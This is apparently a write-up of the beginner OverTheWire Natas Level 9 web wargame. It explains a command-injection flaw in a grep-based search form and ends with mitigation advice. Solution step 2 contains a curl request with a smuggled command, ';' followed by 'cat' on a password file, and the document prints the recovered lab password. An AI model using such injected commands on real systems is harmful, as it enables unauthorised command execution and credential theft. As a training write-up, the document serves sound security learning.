# OverTheWire Natas — Level 9

**Platform:** OverTheWire Natas (free web wargame — no account, no payment)
**Lab type:** Web security / command injection
**Difficulty:** Beginner
**Solved:** 9 December 2026
**Connection:** `http://natas9.natas.labs.overthewire.org/` (password from Level 8)

## Objective

Find the password for natas10. The page is a word search: "Find words containing:".

## Solution

1. Log in as `natas9` (password from Level 8). The form sends `needle` to the server, which runs it in a shell command like:
   ```
   grep -i "$needle" dictionary.txt
   ```
   The input is not sanitised, so shell metacharacters are executed.
2. Inject a second command after the search term:
   ```
   curl -u natas9:<password> --data-urlencode "needle=x; cat /etc/natas_webpass/natas10" -d "submit=1" http://natas9.natas.labs.overthewire.org/
   ```
   The `;` ends the grep command and `cat` prints the password file. Output starts with:
   ```
   EgjlkzB6E8LJyf2Obt4q7q4ewt5ZWSNv
   ```

## Result

Password for natas10: `EgjlkzB6E8LJyf2Obt4q7q4ewt5ZWSNv` — verified by logging in as natas10 (HTTP 200).

## Practical Explanation

- **Command injection:** user input placed into a shell command lets the attacker run arbitrary commands. `;` chains a new command, `|` pipes, `&&` chains on success.
- **The password file is readable by the web user:** once code execution is achieved, `/etc/natas_webpass/natas10` is just a file read away.

## Lessons Learned

- Any input that reaches a shell is a command-injection candidate — test `;`, `|`, `&&`, `$()` and backticks.
- The output of the injected command appears in the page, so `cat` on the target file is enough.

## Mitigation

- Never build shell commands from user input. Use language-native functions (e.g. PHP's own search) instead of `passthru`/`shell_exec`.
- If a shell call is unavoidable, escape arguments (`escapeshellarg`) and use an allowlist.
